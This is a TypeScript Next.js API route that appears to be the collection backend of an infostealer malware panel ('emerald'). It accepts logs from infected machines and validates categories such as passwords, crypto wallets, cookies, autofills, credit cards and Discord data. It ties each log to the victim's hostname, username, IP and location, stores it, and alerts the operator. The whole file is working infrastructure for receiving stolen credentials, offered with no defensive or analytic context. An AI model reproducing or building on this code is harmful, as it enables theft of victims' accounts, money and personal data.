import { agentFromRequest } from "@/lib/agent-auth";
import { dispatchNotifications } from "@/lib/notify";
import { db } from "@/lib/db";
import { publishJson } from "@/lib/redis";
import { z } from "zod";

const schema = z.object({
  clientId: z.string().min(1),
  module: z.string().min(1).max(80),
  category: z.enum([
    "hits",
    "discord",
    "passwords",
    "wallets",
    "cookies",
    "autofills",
    "creditcards",
    "keywords",
  ]),
  data: z.record(z.string(), z.unknown()),
});

export async function POST(req: Request) {
  const user = await agentFromRequest(req);
  if (!user) return Response.json({ error: "Invalid agent token" }, { status: 401 });
  const parsed = schema.safeParse(await req.json().catch(() => null));
  if (!parsed.success) return Response.json({ error: "Bad payload" }, { status: 400 });
  const body = parsed.data;

  const session = await db.session.findFirst({
    where: { clientId: body.clientId, ownerId: user.id },
  });
  if (!session) return Response.json({ error: "Unknown client" }, { status: 404 });

  const log = await db.logEntry.create({
    data: {
      ownerId: user.id,
      sessionId: session.id,
      module: body.module,
      category: body.category,
      data: body.data as object,
    },
  });
  await db.session.update({ where: { id: session.id }, data: { lastSeen: new Date() } });

  await Promise.allSettled([
    dispatchNotifications(
      user.id,
      { hostname: session.hostname, user: session.user, ip: session.ip, geo: session.geo },
      { module: body.module, category: body.category, data: body.data },
    ),
    publishJson("emerald:log", {
      ownerId: user.id,
      clientId: session.clientId,
      category: body.category,
      module: body.module,
      id: log.id,
    }),
  ]);

  return Response.json({ ok: true, id: log.id });
}
